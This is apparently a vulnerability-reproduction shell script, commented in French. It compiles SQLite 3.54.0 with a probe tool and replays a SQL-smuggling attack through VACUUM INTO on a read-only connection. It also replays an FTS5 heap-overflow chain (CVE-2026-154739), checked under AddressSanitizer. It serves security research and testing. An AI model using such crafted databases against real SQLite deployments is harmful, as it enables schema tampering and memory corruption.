#!/bin/sh
# Rejoue les tests VACUUM SQL smuggling + FTS5 (CVE-2026-154739) sur SQLite 3.54.0.
# Usage : AMAL=/chemin/sqlite-amalgamation-3540000 ./run_tests.sh
set -eu
HERE=$(cd "$(dirname "$0")" && pwd)
AMAL=${AMAL:-/tmp/sqlite/amal354/sqlite-amalgamation-3540000}
OUT=${OUT:-/tmp/sqlite-sim}
if [ ! -f "$AMAL/sqlite3.c" ] || [ ! -f "$AMAL/shell.c" ]; then
  echo "Amalgame introuvable. AMAL doit pointer sur sqlite-amalgamation-3540000 (sqlite3.c + shell.c)."
  echo "Telecharger : https://www.sqlite.org/2026/sqlite-amalgamation-3540000.zip"
  exit 1
fi
mkdir -p "$OUT"
FLAGS="-DSQLITE_ENABLE_FTS5 -DSQLITE_ENABLE_FTS3 -DSQLITE_ENABLE_FTS3_PARENTHESIS -DSQLITE_ENABLE_FTS3_TOKENIZER -DSQLITE_ENABLE_FTS4 -DSQLITE_ENABLE_RTREE -DSQLITE_ENABLE_DBSTAT_VTAB -DSQLITE_ENABLE_MATH_FUNCTIONS -DSQLITE_ENABLE_COLUMN_METADATA -DSQLITE_ENABLE_PERCENTILE -DSQLITE_ENABLE_PREUPDATE_HOOK -DSQLITE_ENABLE_STMT_SCANSTATUS -DSQLITE_ENABLE_BYTECODE_VTAB -DSQLITE_ENABLE_NORMALIZE -DSQLITE_ENABLE_CARRAY -DSQLITE_DEFAULT_RECURSIVE_TRIGGERS=1 -DSQLITE_DQS=0"
gcc -O1 -g -o "$OUT/sim" "$HERE/../../src/probe/vacuum_probe.c" "$AMAL/sqlite3.c" -I"$AMAL" $FLAGS -lpthread -ldl -lm
gcc -O1 -g -fsanitize=address -fno-omit-frame-pointer -o "$OUT/sim_asan" "$HERE/../../src/probe/vacuum_probe.c" "$AMAL/sqlite3.c" -I"$AMAL" $FLAGS -lpthread -ldl -lm
gcc -O1 -g -o "$OUT/sqlite3_354" "$AMAL/shell.c" "$AMAL/sqlite3.c" -I"$AMAL" $FLAGS -lpthread -ldl -lm

cd "$OUT"
rm -f t_*.db

echo "== 1. SQL smuggling (SELECT 42) via VACUUM INTO, connexion READONLY sans writable_schema"
"$OUT/sim" gen-select t_sel.db
"$OUT/sim" dump t_sel.db
"$OUT/sim" run t_sel.db t_sel_out.db
printf '.dbconfig defensive off\n.dbconfig writable_schema on\nSELECT rowid,type,name,rootpage,substr(sql,1,60) FROM sqlite_schema ORDER BY rowid;\nSELECT rowid,* FROM pwn;\n' | "$OUT/sqlite3_354" t_sel_out.db || true

echo
echo "== 2. Chaine FTS5 (CVE-2026-154739) via VACUUM INTO sous ASan (attendu : heap-buffer-overflow)"
"$OUT/sim" gen-fts5 t_fts.db
ASAN_OPTIONS=detect_leaks=0 "$OUT/sim_asan" run t_fts.db t_fts_out.db 2>&1 | \
  grep -E 'ERROR: AddressSanitizer|READ of size|WRITE of size|in sqlite3Fts5GetVarint32|in fts5ExprNearIsMatch|in execSql|in sqlite3RunVacuum' || true

echo
echo "== 3. Controle : VACUUM sans ASan (pas de crash attendu, renvoie rc=0)"
"$OUT/sim" run t_fts.db t_fts_out2.db || true
